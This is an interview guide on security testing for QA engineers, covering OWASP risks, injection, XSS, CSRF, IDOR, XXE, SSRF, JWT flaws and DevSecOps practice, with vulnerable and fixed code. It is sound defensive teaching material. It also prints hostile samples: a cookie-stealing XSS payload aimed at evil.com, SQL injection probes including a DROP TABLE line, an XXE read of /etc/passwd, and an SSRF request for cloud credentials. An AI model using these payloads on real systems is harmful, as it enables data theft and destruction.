# 42. Security Testing — QA/SDET Interview Guide

*Covers application/web/API security testing concepts and frequently asked interview questions, organized Easy → Medium → Hard → Advanced. Examples show illustrative vulnerable-vs-fixed code patterns for educational/defensive-testing purposes — this guide is about how to *test for and prevent* these issues, not how to attack real systems. Ties into the OWASP API Security Top 10 discussion in the API Testing guide (file 18 Q28) and the AI-agent-specific security content in file 13/37.*

**Difficulty tiers:** Easy → Medium → Hard → Advanced.

---

## EASY

### 1. What is security testing, and why is it treated as a distinct discipline from functional testing?

**Answer:** Security testing verifies that an application protects data and functionality from unauthorized access, disclosure, tampering, or destruction — asking "can this be misused/broken into," not just "does this work as intended for a legitimate user." It's distinct from functional testing because the tester must adopt an **adversarial mindset** — actively trying to violate the system's assumptions (can I access another user's data, can I bypass this check) rather than confirming intended behavior. A feature can pass every functional test perfectly while being completely insecure (e.g. a checkout flow that calculates totals correctly for every legitimate input but has zero protection against a manipulated request bypassing payment entirely).

---

### 2. What is the OWASP Top 10?

**Answer:** A regularly updated, community-driven list (by the Open Web Application Security Project) of the ten most critical web application security risks, used industry-wide as a baseline checklist for security testing/awareness. The 2021 edition: **A01 Broken Access Control**, **A02 Cryptographic Failures**, **A03 Injection**, **A04 Insecure Design**, **A05 Security Misconfiguration**, **A06 Vulnerable and Outdated Components**, **A07 Identification and Authentication Failures**, **A08 Software and Data Integrity Failures**, **A09 Security Logging and Monitoring Failures**, **A10 Server-Side Request Forgery (SSRF)**. Naming this list explicitly in an interview signals baseline security awareness — most subsequent questions in this guide map to one of these ten categories.

---

### 3. What is SQL Injection, and what makes an application vulnerable to it?

**Answer:** SQL Injection occurs when untrusted user input is concatenated directly into a SQL query string, letting an attacker inject their own SQL logic that the database then executes as part of the intended query.
```python
# VULNERABLE — user input concatenated directly into the query string
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
# If username = "admin' --", the query becomes:
# SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
# The "--" comments out the password check entirely, logging in as admin with no valid password.
```
```python
# FIXED — parameterized query; user input is always treated as DATA, never as executable SQL
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s", (username, password))
```
**Testing approach:** send classic probe strings (`' OR '1'='1`, `admin'--`) into every input field and observe whether behavior changes unexpectedly (unauthorized login, a 500 error suggesting the raw input reached the DB layer) — ties directly to API Testing guide file 18 Q29's deeper coverage of this technique.

---

### 4. What is Cross-Site Scripting (XSS)?

**Answer:** XSS occurs when an application includes untrusted user input in a web page's output without proper encoding/sanitization, letting an attacker inject JavaScript that executes in *other users'* browsers when they view the affected page.
```html
<!-- VULNERABLE — user's comment rendered directly into HTML with no encoding -->
<div>Comment: {{ user_comment }}</div>
<!-- If user_comment = <script>document.location='http://evil.com/steal?cookie='+document.cookie</script> -->
<!-- that script now runs in EVERY visitor's browser who views this comment -->
```
```html
<!-- FIXED — output-encode user-supplied content before rendering -->
<div>Comment: {{ user_comment | escape }}</div>
<!-- renders the literal text &lt;script&gt;...&lt;/script&gt; instead of executing it -->
```
Three types worth naming: **Stored XSS** (malicious script saved in the DB, served to every visitor — the example above), **Reflected XSS** (script embedded in a URL parameter, executed when a victim clicks a crafted link), **DOM-based XSS** (the vulnerability is in client-side JS manipulating the DOM unsafely, never even touching the server).

---

### 5. What is CSRF (Cross-Site Request Forgery)?

**Answer:** CSRF tricks an already-authenticated user's browser into unknowingly submitting a request to a target site — since the browser automatically attaches the user's session cookies to any request to that domain, a malicious page can trigger a state-changing action (transfer funds, change email) on the victim's behalf without their knowledge, as long as they're logged in.
```html
<!-- A malicious page the victim visits while already logged into bank.com -->
<img src="https://bank.com/transfer?to=attacker&amount=1000" style="display:none">
<!-- The victim's browser automatically sends their bank.com session cookie with this request -->
```
**Prevention/testing:** a properly-protected endpoint requires a unique, unpredictable **CSRF token** (embedded in the legitimate form, not derivable by an attacker) submitted alongside the request — test that a request missing or with a wrong CSRF token is rejected, and that state-changing actions never rely on GET requests alone (Q9 in the Medium section covers this in more depth).

---

### 6. What is the difference between Authentication and Authorization?

**Answer:** **Authentication** verifies *who you are* (login with a valid username/password, a valid token). **Authorization** verifies *what you're allowed to do* once identified (can this authenticated user access this specific resource/perform this specific action). A common, high-impact bug class is confusing the two — an endpoint that correctly requires *authentication* (any logged-in user can call it) but forgets to check *authorization* (whether *this* logged-in user should be allowed to access *this specific* record) — this exact gap is what Broken Access Control (Hard section) and IDOR (Medium section) are about.

---

### 7. Why does HTTPS matter for security testing, and what would you check?

**Answer:** HTTPS (TLS-encrypted HTTP) protects data in transit from eavesdropping and tampering by a network-level attacker (a classic "man-in-the-middle" position — a public WiFi network, a compromised router). Testing checks: the site **redirects all HTTP traffic to HTTPS** (no plaintext fallback available at all), **no mixed content** (an HTTPS page loading any resource — a script, an image — over plain HTTP, which undermines the page's own security), and the **certificate is valid** (not expired, not self-signed in production, matches the domain).

---

### 8. What is the difference between a vulnerability, a threat, and a risk?

**Answer:** A **vulnerability** is a weakness in the system itself (an unpatched library, a missing input validation check). A **threat** is a potential danger that could exploit a vulnerability (a specific attacker or attack technique). **Risk** is the combination of likelihood and impact if a threat successfully exploits a vulnerability — risk is what actually drives prioritization (a critical vulnerability with a very low likelihood of exploitation, e.g. requiring physical server access, may be lower *risk* — and thus lower priority to fix immediately — than a medium-severity vulnerability that's trivially exploitable by anyone on the internet).

---

### 9. What is Session Hijacking?

**Answer:** An attacker obtains and reuses a legitimate user's session identifier (session cookie/token) to impersonate them without needing their actual credentials — obtained via XSS (stealing `document.cookie`, Q4), network sniffing (unencrypted HTTP, Q7), or session fixation (tricking a victim into using a session ID the attacker already knows). Testing/prevention: session cookies should be marked `HttpOnly` (inaccessible to JavaScript, blocking the XSS-cookie-theft vector directly), `Secure` (never sent over plain HTTP), and `SameSite` (restricting cross-site sending, which also helps against CSRF, Q5) — and sessions should be invalidated/regenerated on login and logout, not reused indefinitely.

---

### 10. Name common security testing tools and what each is used for.

**Answer:** **Burp Suite** — the industry-standard interactive web app security testing proxy (intercept/modify requests, automated + manual scanning, repeater for crafting probe requests). **OWASP ZAP** — a free, open-source alternative to Burp with similar core capabilities, good for CI-integrated automated scanning. **Nmap** — network/port scanning, discovering open ports and running services. **sqlmap** — automates SQL injection detection and exploitation for authorized testing. **Nikto** — a web server scanner checking for known vulnerable files/misconfigurations. A well-rounded answer distinguishes automated scanners (fast, broad, but higher false-positive rate and limited to known patterns) from manual/interactive tools (Burp/ZAP's proxy mode) needed for business-logic-specific and novel vulnerability classes automated scanners can't reason about.

---

## MEDIUM

### 11. How would you test for weak SSL/TLS configuration?

**Answer:** Beyond just "is HTTPS present" (Q7): check that **weak/deprecated protocol versions** (SSLv3, TLS 1.0/1.1) are disabled server-side, only TLS 1.2+ is accepted; check for **weak cipher suites** (e.g. those using RC4, or without forward secrecy) being disabled; verify **certificate chain validity** (correct intermediate certificates served, not just the leaf cert); and check for known TLS-implementation vulnerabilities (Heartbleed, POODLE) if the server stack/version is old enough to be at risk. Practical tooling: `testssl.sh` or Qualys SSL Labs' online scanner automate this whole checklist against a live endpoint.

---

### 12. What is Broken Authentication, and how would you test for it?

**Answer:** A broad OWASP category covering weaknesses in login/session management letting an attacker compromise credentials or hijack sessions. Test cases: **no account lockout / rate limiting** after repeated failed login attempts (enabling brute-force — Q20 covers this in depth); **weak password policy** accepted (`password123` allowed); **credentials sent in the URL** (query string) rather than the request body, where they'd end up logged in server/proxy access logs; **session ID predictability** (sequential or otherwise guessable session tokens); **no session invalidation on logout** (the "logged out" session token still works if replayed); and **password reset flow weaknesses** (a reset token that's predictable, doesn't expire, or is guessable/brute-forceable).

---

### 13. What is Sensitive Data Exposure, and how would you test for it?

**Answer:** Occurs when sensitive data (passwords, card numbers, PII, session tokens) is exposed due to inadequate protection — stored in plaintext, transmitted unencrypted, logged where it shouldn't be, or overexposed in an API response. Testing: check password storage uses a proper adaptive hashing algorithm (bcrypt/scrypt/Argon2 — never plain MD5/SHA1, and never plaintext); check API responses for **overexposure** (does a `GET /users/1` response include a `passwordHash` or internal fields the client never needed, ties to API Testing guide file 18 Q1's discussion of REST design); check application/server logs for accidentally-logged secrets (a debug log printing a full request body including a password field); and check error messages don't leak sensitive internals (a stack trace revealing a DB connection string).

---

### 14. What is Security Misconfiguration, and give concrete examples?

**Answer:** Insecure default settings, incomplete configurations, or unnecessary features left enabled — one of the most common real-world root causes of breaches precisely because it's not a code bug, just an operational oversight. Examples: **default credentials** left unchanged (an admin panel still using `admin/admin`); **verbose error pages** in production revealing stack traces/framework versions; **directory listing enabled** on a web server, exposing files not meant to be browsable; **unnecessary HTTP methods enabled** (`TRACE`, `PUT` on an endpoint that should only support `GET`/`POST`); **overly permissive CORS** (`Access-Control-Allow-Origin: *` combined with credentialed requests — ties to Web Testing guide file 19's/API Testing guide's CORS discussion); and **cloud storage buckets** (S3, etc.) left publicly readable/writable.

---

### 15. What is IDOR (Insecure Direct Object Reference), and how do you test for it?

**Answer:** IDOR occurs when an application exposes a direct reference to an internal object (a database ID, a filename) and fails to verify the requesting user is actually authorized to access *that specific* object — the modern OWASP API Top 10 term for this exact issue is **BOLA (Broken Object Level Authorization)**, covered in depth in API Testing guide file 18 Q28.
```
GET /api/invoices/1042      -> your own invoice, correctly returned
GET /api/invoices/1043      -> a DIFFERENT user's invoice — if this ALSO returns 200 with data, it's IDOR
```
**Testing approach:** as User A, note an object ID belonging to User A; log in as User B and request that same ID directly — a correctly-authorized system returns 403/404; a vulnerable one returns the data. This should be tested systematically across **every** resource-by-ID endpoint in an application, not spot-checked on just the "obviously sensitive" ones, since IDOR is consistently one of the most common real-world vulnerability classes found in bug bounty programs precisely because it's easy to introduce (a missing single ownership check) and easy to miss in review.

---

### 16. How would you manually test for XSS in a web form?

**Answer:** Enter a range of probe payloads into every input field (and URL parameters, headers where applicable) and observe how the application renders them back:
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
"><svg onload=alert('XSS')>
```
A vulnerable application executes the alert (visible as a popup) or reflects the raw, unencoded tag into the page source (visible in "View Source" even if the alert didn't fire due to a partial filter). A properly-protected application either **rejects** the input outright (validation) or **renders it as inert text** (`&lt;script&gt;...`, output encoding) — test both the immediate response and any page where that stored input is *later* displayed (comments, profile fields, admin dashboards viewing user-submitted data), since stored XSS often surfaces on a completely different page than where the payload was submitted.

---

### 17. How would you manually test for SQL Injection?

**Answer:** Send classic probe strings into input fields, URL parameters, and even headers/cookies that get used in a query, watching for anomalous behavior:
```
' OR '1'='1                 -- classic auth-bypass probe
' OR SLEEP(5)--              -- time-based blind probe: a 5-second delayed response confirms injection
'; DROP TABLE users;--        -- destructive probe (NEVER run against production — test env only)
1' UNION SELECT null,null--   -- UNION-based probe to extract data from other tables
```
**Correct behavior:** a 400 validation error or the input safely treated as a literal string with no behavioral change. **Vulnerable behavior:** a 500 error (raw input reached the DB unescaped), an unexpected authentication bypass, or an observable timing delay matching the injected `SLEEP()` call. As noted in API Testing guide file 18 Q29, this class of manual probing is useful for a functional tester's basic smoke pass, but comprehensive injection testing is really the domain of dedicated DAST tools (Burp/ZAP/sqlmap) and should be flagged as such.

---

### 18. What is a CSRF token, and how exactly does it prevent CSRF?

**Answer:** A CSRF token is a unique, unpredictable, per-session (or per-request) value embedded in a legitimate form/request that the server validates before performing any state-changing action. It prevents CSRF (Q5) because an attacker's malicious page has no way to know or predict this token — they can forge the request's *URL and parameters*, but not a valid token value, so the forged request is rejected. Testing: submit a state-changing request with the token **missing** entirely, then with an **invalid/expired** token, then with **another user's valid token** — all three should be rejected; also verify the token isn't derivable from anything public (a static value, a value visible in the URL/GET request that an attacker's page could read via a referrer leak).

---

### 19. What is Clickjacking, and how would you test for/prevent it?

**Answer:** An attacker overlays/embeds a legitimate page in an invisible `<iframe>` on their own malicious page, tricking the victim into clicking something they don't realize they're interacting with (e.g. an invisible "Delete Account" button positioned under an enticing "Claim your prize" button). Prevention: the `X-Frame-Options` header (`DENY` or `SAMEORIGIN`) or the modern `Content-Security-Policy: frame-ancestors 'none'` directive tells browsers to refuse rendering the page inside a frame at all. **Testing:** attempt to embed the target page in a simple test `<iframe src="https://target.com">` on a local test HTML page — if it renders, the protection is missing or misconfigured.

---

### 20. How would you test rate limiting and brute-force protection on a login endpoint?

**Answer:** Send repeated failed login attempts in quick succession and verify: the endpoint **locks the account or throttles** after a defined threshold (e.g. 5 failed attempts), returns a clear rate-limit signal (429, or a CAPTCHA challenge) rather than continuing to process attempts indefinitely; the **lockout/throttle can't be trivially bypassed** by rotating the source IP (if IP-based) or by varying request headers slightly; and — importantly — that the lockout mechanism itself isn't abusable as a **denial-of-service vector against a legitimate user** (an attacker deliberately failing login 5 times for a *known* victim's username to lock them out of their own account — a real tradeoff worth naming explicitly: strict lockout policies can themselves become an attack surface, which is why many modern systems favor increasing delays / CAPTCHA over an outright account lock).

---

### 21. What are common security-related HTTP response headers, and what does each do?

**Answer:**
- **`Content-Security-Policy` (CSP)** — restricts which sources scripts/styles/images can be loaded from, a strong secondary defense against XSS even if an injection slips through.
- **`X-Frame-Options`** — prevents clickjacking (Q19).
- **`Strict-Transport-Security` (HSTS)** — forces browsers to only ever connect via HTTPS to this domain, even if a user types `http://` or clicks an old HTTP link, preventing an SSL-stripping downgrade attack.
- **`X-Content-Type-Options: nosniff`** — stops browsers from MIME-sniffing a response into an unintended, more dangerous content type.
- **`Referrer-Policy`** — controls how much URL information is leaked to other sites via the `Referer` header when a user navigates away.
Testing: inspect response headers on every environment (many teams correctly set these in production but forget staging/dev, which is a real, findable gap) using browser DevTools' Network tab or a quick `curl -I`.

---

### 22. Why does input validation matter for security, beyond just data quality?

**Answer:** Nearly every vulnerability in this guide — SQLi (Q3), XSS (Q4), and many others — fundamentally exploits a place where untrusted input was trusted and processed without adequate validation/sanitization first. Robust input validation (allow-listing expected formats/types/ranges rather than block-listing known-bad patterns, since block-lists are trivially bypassed by a creative attacker finding an unlisted variant) is a foundational, broad-spectrum defense underlying almost the entire OWASP Top 10 — which is why "always validate input, never trust the client" is the single most repeated principle across application security guidance.

---

## HARD

### 23. What is Broken Access Control, and how do you systematically test for it across an application?

**Answer:** The #1 category in the current OWASP Top 10 — any failure to properly enforce what an authenticated user is permitted to do, encompassing IDOR/BOLA (Q15), **vertical privilege escalation** (a regular user accessing admin-only functionality by directly calling an admin endpoint/URL the UI doesn't expose to them), and **horizontal privilege escalation** (one regular user accessing another same-level user's data — the IDOR case, generalized). Systematic testing approach:
1. **Map every endpoint and its intended access level** (public, authenticated-any-user, owner-only, admin-only) as an explicit matrix before testing — you can't systematically test authorization without first defining what the *correct* authorization rule for each endpoint actually is.
2. **Test every combination**: an unauthenticated request to each protected endpoint, a low-privilege user's request to each higher-privilege endpoint, and one user's request against another user's owned resources.
3. **Test both UI-hidden and directly-called access** — an endpoint correctly hidden from a regular user's UI navigation is *not* the same as it being correctly access-controlled server-side; always test by calling the endpoint directly (via a REST client), never relying on "the button isn't visible" as proof of security.
4. **Test forced browsing** to predictable admin URLs (`/admin`, `/api/v1/admin/users`) even without any UI link pointing to them.

---

### 24. What is XXE (XML External Entity) injection?

**Answer:** Occurs when an application parses XML input and the XML parser is configured to resolve **external entities** — letting an attacker craft XML that reads local files, makes outbound network requests (an SSRF vector, Q26), or causes denial of service (the "billion laughs" exponential entity-expansion attack).
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<userInfo><name>&xxe;</name></userInfo>
<!-- if the parser resolves external entities, &xxe; is replaced with the contents of /etc/passwd -->
```
**Prevention/testing:** verify the XML parser has external entity resolution and DTD processing **disabled by default** (most modern XML libraries support this as a configuration flag — e.g. Java's `DocumentBuilderFactory.setFeature(...DISALLOW_DOCTYPE_DECL, true)`); test by submitting the payload above (with a harmless file path in a test environment) and confirming the response doesn't leak file contents.

---

### 25. What is Insecure Deserialization?

**Answer:** Occurs when an application deserializes untrusted data without validation, and the deserialization process itself can be manipulated to execute arbitrary code or manipulate application logic — particularly dangerous in languages/frameworks where deserializing an object can trigger method calls as a side effect (Java's `readObject()`, Python's `pickle`, PHP's `unserialize()`). Testing: identify any endpoint accepting a serialized object format (not just JSON — check for Java serialized objects, `.NET` `BinaryFormatter` data, PHP serialized strings) from an untrusted source, and verify the application either avoids deserializing untrusted data entirely (preferred — using a safe format like JSON with strict schema validation instead) or uses a hardened deserialization approach (allow-listing permitted classes). Python's `pickle.load()` on untrusted input is a direct, well-documented real-world example of this exact vulnerability class — never unpickle data from an untrusted source.

---

### 26. What is Server-Side Request Forgery (SSRF)?

**Answer:** Occurs when an application accepts a user-supplied URL and fetches it server-side (e.g. "import an image from this URL," a webhook callback registration), and an attacker points that URL at an **internal-only** resource the server can reach but the attacker couldn't reach directly — internal admin panels, or notoriously, a cloud provider's **instance metadata endpoint** (`http://169.254.169.254/`), which can leak cloud credentials.
```
POST /api/import-avatar
{"imageUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```
If the server fetches this URL and returns/uses the response, it may leak the cloud instance's IAM credentials directly to the attacker. **Testing:** submit URLs pointing at `localhost`, `127.0.0.1`, internal IP ranges (`10.x`, `172.16.x`, `192.168.x`), and cloud metadata endpoints into any server-side-URL-fetching feature, and verify the application allow-lists permitted destinations rather than fetching anything the user supplies.

---

### 27. How would you test for authentication bypass vulnerabilities?

**Answer:** Beyond brute-force (Q20), test structural bypass techniques: **parameter tampering** (does adding `&isAdmin=true` to a request, or modifying a hidden form field, change access level — ties to API Testing guide file 18 Q28's mass-assignment discussion); **forced browsing past an auth check** (accessing a page/API two or three steps into a flow directly, skipping the step that would normally have enforced login); **HTTP method/verb tampering** (an endpoint correctly protected for `GET` but the same route accepting an unauthenticated `POST`/`PUT`); **path/case manipulation** (`/Admin` vs `/admin`, trailing slashes, URL encoding tricks — some naive access-control implementations only match the exact expected string); and **response manipulation** (in a poorly-designed client-side-only check, does intercepting and modifying an API response from `{"authenticated": false}` to `{"authenticated": true}` via a proxy like Burp actually grant access, revealing the check was never enforced server-side at all).

---

### 28. What are common JWT (JSON Web Token) vulnerabilities, and how would you test for them?

**Answer:**
- **Algorithm confusion / `alg: none`** — some JWT libraries historically accepted a token with `"alg": "none"` and no signature at all as valid; test by crafting a token with the payload modified and the algorithm set to `none`, confirming the server correctly rejects it.
- **RS256-to-HS256 confusion** — if a server expects RS256 (asymmetric, verified with a public key) but a vulnerable implementation also accepts HS256 (symmetric), an attacker who knows the public key can re-sign a forged token using the public key *as* the HMAC secret; test by attempting exactly this substitution.
- **Weak/guessable HMAC secret** — for HS256-signed tokens, test whether the signing secret is brute-forceable (tools like `hashcat` support this directly against a captured JWT).
- **Missing expiry (`exp`) enforcement** — send a request with a token whose `exp` claim is in the past and confirm it's rejected, not silently accepted (ties to API Testing guide file 18 Q15's JWT validation checklist).
- **No signature verification at all** — modify the payload (e.g. change `"role": "user"` to `"role": "admin"`) while leaving the original signature untouched, and confirm the server actually re-validates the signature against the *modified* payload (it should fail) rather than trusting the payload's claims without re-verifying.

---

### 29. How would you test for privilege escalation vulnerabilities?

**Answer:** Distinguish and test both directions explicitly (per Q23's vertical/horizontal framing): **vertical** — as a low-privilege user, attempt every admin-only action directly (API calls, not just UI navigation) and confirm each is rejected; also test whether a **self-service profile update** endpoint naively accepts a client-supplied `role`/`isAdmin` field the API wasn't meant to expose as writable (mass assignment, again tying to API Testing guide file 18 Q28). **Horizontal** — as User A, attempt to read/modify User B's same-tier resources (the IDOR pattern, Q15). Also worth testing: **privilege escalation via a legitimately-granted lower privilege combined creatively** — e.g. a user with "edit their own profile" permission discovering they can also edit a field that indirectly grants broader access (like a team/organization ownership flag) — this class of bug requires understanding the *business logic*, not just running an automated scanner, and is exactly the kind of gap that separates thorough manual security testing from tool-driven scanning alone.

---

### 30. What is a Race Condition (TOCTOU) vulnerability, and how would you test for it?

**Answer:** Time-Of-Check-To-Time-Of-Use — a vulnerability where a security check and the action it's meant to gate happen as two separate steps, leaving a window where an attacker can exploit the gap between them (directly related to Database Testing guide file 20 Q15's lost-update discussion, but framed here as a *security* issue rather than purely a data-integrity one). Classic example: a "redeem coupon code" endpoint that checks "has this code been used?" then, in a separate step, marks it used — firing many concurrent requests with the same code before the first one completes can let an attacker redeem it multiple times. **Testing:** fire the same request (a coupon redemption, a fund withdrawal, an inventory purchase of the last unit) concurrently via multiple simultaneous connections (tools like Burp's "Turbo Intruder" are purpose-built for this exact timing-sensitive concurrent-request testing) and verify the system correctly allows only the intended single success rather than multiple.

---

### 31. How would you perform a security assessment specifically on an API (referencing the OWASP API Security Top 10)?

**Answer:** This maps directly to the in-depth answer already given in API Testing guide file 18 Q28 — the key categories worth naming again briefly here for completeness: **BOLA** (Q15's IDOR, the most common real API vuln), **Broken Authentication**, **Broken Object Property Level Authorization** (mass assignment), **Unrestricted Resource Consumption** (no pagination/size/rate limits), **Broken Function Level Authorization** (Q23's vertical escalation via direct URL access), **SSRF** (Q26), **Security Misconfiguration** (Q14), **Injection** (Q3/Q17), **Improper Inventory Management** (an old, unpatched API version still reachable), and **Unsafe Consumption of 3rd-Party APIs**. A strong interview answer notes that API-specific security testing differs from traditional web app testing in emphasis — since there's no browser-rendered UI to hide functionality behind, *every* endpoint the API exposes is a direct, equally-reachable attack surface regardless of whether any client application actually calls it.

---

### 32. What is Subdomain Takeover, and how would you test for it?

**Answer:** Occurs when a DNS record (typically a CNAME) points to a third-party service (a cloud storage bucket, a SaaS hosting platform) that the organization has since **stopped using but forgotten to remove the DNS record for** — an attacker who notices the dangling CNAME can register/claim that same resource on the third-party service themselves, effectively taking control of content served under the organization's own trusted subdomain (e.g. `forgotten.company.com` still pointing at a deprovisioned `some-app.herokuapp.com`, which an attacker can now re-register). **Testing:** enumerate an organization's subdomains (via DNS records, certificate transparency logs) and check each CNAME target for signs of an unclaimed/deprovisioned third-party resource (many services return a distinctive "no such app/site" error page that's a reliable takeover indicator) — this is a real, still-actively-exploited vulnerability class specifically because it stems from operational cleanup gaps (a decommissioned service) rather than a code bug, similar in spirit to Security Misconfiguration (Q14).

---

## ADVANCED

### 33. How would you design a security testing strategy integrated into a CI/CD pipeline (DevSecOps)?

**Answer:** "Shift security left" — integrate automated security checks at multiple pipeline stages rather than a single pre-release manual pentest, mirroring the CI/CD guide's (file 21) general fast-gate/scheduled-full-suite philosophy applied to security specifically:
- **SAST (Static Application Security Testing)** — scans source code for known-insecure patterns (e.g. string-concatenated SQL, hardcoded secrets) on every commit/PR — fast, no running application needed, but higher false-positive rate and blind to runtime/business-logic issues.
- **SCA (Software Composition Analysis)** — scans third-party dependencies for known CVEs (`npm audit`, `pip-audit`, Snyk, Dependabot) — critical given how much of a modern application's attack surface is inherited from dependencies, not first-party code (OWASP's "Vulnerable and Outdated Components" category).
- **DAST (Dynamic Application Security Testing)** — runs an automated scanner (OWASP ZAP in headless/CI mode) against a deployed test environment, catching runtime-only issues SAST can't see (misconfigured headers, actual injection behavior) — slower, so typically run on a scheduled/nightly basis or against a staging deploy rather than every commit.
- **Secrets scanning** — a dedicated gate (gitleaks, truffleHog) preventing credentials from ever being committed to the repo in the first place, ideally as a pre-commit hook *and* a CI gate as defense in depth.
- **Severity-based gating**, not all-or-nothing — critical/high findings block the pipeline; medium/low findings are tracked but don't block, avoiding the same "gate too strict too early, gets disabled" failure mode covered for accessibility testing (file 22 Q15) and applicable here identically.
- **Manual penetration testing on a periodic cadence** (quarterly, or before major releases) as a complement, not a replacement — automated tooling in the pipeline catches known patterns at scale; it doesn't replace human-driven business-logic and novel-vulnerability testing (Q29's point about creative privilege-escalation chains).

---

### 34. Walk through a realistic multi-step attack chain combining several individually "medium" findings into a critical compromise.

**Answer:** This is exactly the kind of synthesis question distinguishing senior security-testing maturity — individual findings are often triaged in isolation, but real-world breaches usually chain several together:
1. **Reconnaissance** — an attacker finds a **Security Misconfiguration** (Q14): a verbose error page on a staging environment accidentally left internet-reachable, leaking the framework version and an internal API path structure.
2. **Initial foothold** — using that leaked path structure, the attacker finds an **IDOR/BOLA** (Q15) on an internal admin API that was assumed "hidden" since it's not linked from any UI, but is directly reachable.
3. **Privilege escalation** — through that IDOR, the attacker retrieves another user's session token (a **Sensitive Data Exposure** issue, Q13 — the API response included a token field it shouldn't have exposed at all).
4. **Lateral movement** — that stolen token belongs to a user with slightly elevated permissions, which the attacker uses to trigger an **SSRF** (Q26) via a URL-import feature, reaching the internal cloud metadata endpoint and extracting real cloud IAM credentials.
5. **Full compromise** — those cloud credentials grant broader infrastructure access than any single application-layer bug alone would have.
Each individual step might be triaged as "medium" severity in isolation (an internal-only IDOR, a staging-only misconfiguration), but the **combined, chained risk is critical** — this is why a mature security testing/triage process explicitly considers attack chains and compounding risk, not just each finding's standalone severity score in a vacuum, and why "internal only, low risk" as a blanket dismissal for any given finding deserves real scrutiny rather than automatic deprioritization.

---

### 35. How would you test for business logic vulnerabilities that automated scanners structurally can't detect?

**Answer:** Automated scanners (SAST/DAST) pattern-match against *known* vulnerability signatures — they have no understanding of what a specific application's business rules *should* be, so they're structurally blind to a whole class of bugs where every individual request is syntactically "valid" but the *sequence or combination* violates an intended business rule. Examples worth testing manually:
- **Workflow-order bypass** — can a checkout be completed by calling the "confirm payment" endpoint directly, skipping the "apply payment" step entirely (getting free goods)?
- **Negative-value/parameter abuse** — does a "quantity: -5" in an order increase the user's account balance (add negative amount, receive a refund logic path) instead of being rejected?
- **Coupon/promotion stacking** — can a single-use coupon be applied multiple times across parallel requests (ties to Q30's race condition), or can two mutually-exclusive discounts both be applied by manipulating request order?
- **Resource limit/quota bypass** — a "free tier: 3 projects max" limit enforced only in the UI, with no server-side check on the actual creation endpoint.
Testing this class of vulnerability requires genuinely understanding the product's intended business rules first (often working directly from the requirements/spec, similar to the "risk-based test design" theme throughout this guide collection) — it's fundamentally a manual, creative-thinking exercise, not a tool-driven one, and is exactly the kind of gap where a security tester's domain understanding of the *specific* application matters more than generic security tooling expertise.

---

### 36. What is threat modeling, and how would you conduct one for a new feature before it ships?

**Answer:** Threat modeling is a structured, proactive exercise (ideally done at design time, not after the fact) to identify potential threats to a system and design mitigations before implementation, rather than discovering gaps only via later testing/incidents. A common framework: **STRIDE** — **S**poofing (can an attacker impersonate a legitimate user/system), **T**ampering (can data/requests be modified in transit or at rest), **R**epudiation (can a user deny having performed an action, due to inadequate logging/audit trail), **I**nformation Disclosure (can sensitive data leak, Q13), **D**enial of Service (can availability be disrupted), **E**levation of Privilege (Q29). Practical process: draw/diagram the data flow for the new feature (what data moves where, what trust boundaries it crosses — e.g. client-to-server, server-to-third-party-API), then walk through each STRIDE category against each trust boundary, asking "how could this specific threat manifest here, and what mitigates it" — producing a concrete list of security requirements *feeding into* the design, rather than security testing being the first time these questions get asked, post-implementation.

---

### 37. How would you approach security testing for a microservices architecture (service-to-service auth, secrets management)?

**Answer:** Microservices introduce security concerns beyond a single monolithic app's surface, directly extending the API Testing guide's (file 18 Q32) microservices framework-design discussion with a security lens:
- **Service-to-service authentication** — verify internal service calls aren't implicitly trusted just because they originate from inside the network perimeter ("trust the internal network" is an outdated, risky assumption, ties to Q38's Zero Trust discussion) — test that each service independently authenticates calls from other services (mTLS, signed service tokens), not relying on network segmentation alone.
- **Secrets management** — verify credentials/API keys for inter-service communication are pulled from a proper secrets manager (Vault, cloud KMS) with rotation support, never hardcoded in service config or container images — test by inspecting deployed container images/config for accidentally-baked-in secrets.
- **Blast radius containment** — if one service is compromised, test whether its granted permissions/network reachability are scoped narrowly (least privilege, per API Testing guide file 18 Q9) or whether a single compromised low-value service can pivot to reach high-value services/data it has no legitimate need to touch.
- **Distributed authorization consistency** — with authorization logic potentially duplicated/reimplemented across many services, test for **inconsistent enforcement** of the same nominal rule across different services (Service A correctly enforces "user must own this resource," Service B handling the same resource type doesn't) — a realistic, hard-to-catch gap unique to distributed architectures that a single-service-scoped security test would never surface.

---

### 38. What is Zero Trust Architecture, and how does it change your security testing approach?

**Answer:** Zero Trust rejects the traditional "trusted internal network, untrusted external network" model entirely — it assumes **no** request should be implicitly trusted based on network location alone; every request, internal or external, must be authenticated and authorized on its own merits, continuously, not just at a network perimeter. Testing implications: security testing must explicitly verify **internal** service-to-service and internal-user-to-internal-tool access is *just as rigorously authenticated/authorized* as external-facing access (directly extending Q37's point) — a test plan that only probes the external perimeter and assumes "internal = safe" is testing against the outdated model Zero Trust specifically exists to replace. Practically, this means testing **micro-segmentation** (can a compromised internal service/device actually reach only what it's explicitly permitted to, verified by active testing rather than assumed from a network diagram) and **continuous/contextual authorization** (does access get re-evaluated based on changing risk signals — device posture, unusual access patterns — rather than a single one-time login being trusted indefinitely for the whole session).

---

### 39. How would you test for supply-chain/dependency vulnerabilities, and how would you approach a scenario like the real-world Log4Shell incident?

**Answer:** Supply-chain security testing focuses on vulnerabilities introduced via **third-party dependencies** rather than first-party code — a category of risk that's grown dramatically given how much of any modern application is assembled from open-source packages:
- **Automated SCA scanning** (Q33) as the baseline — continuously scanning the dependency tree (including *transitive* dependencies, not just direct ones — Log4Shell's real-world impact was so broad precisely because Log4j was often a deeply transitive dependency many teams didn't even know they had) against known CVE databases.
- **Software Bill of Materials (SBOM)** — maintaining an accurate, queryable inventory of every dependency (direct and transitive) and its exact version across every deployed service, so that when a new critical CVE is disclosed (as with Log4Shell), the organization can answer "which of our systems are actually affected" in minutes via a query, rather than days of manual, panicked auditing across every team's codebase — this SBOM investment is precisely what separates organizations that responded to Log4Shell in hours from those that took weeks.
- **Pinned, reproducible dependency versions** (lockfiles — `package-lock.json`, `requirements.txt` with pinned versions, ties to Python guide file 40 Part 6 §3) so a compromised or backdoored *new* version of a dependency (a real, growing attack vector — malicious package updates/typosquatting) doesn't get silently pulled into a build without an explicit, reviewed version bump.
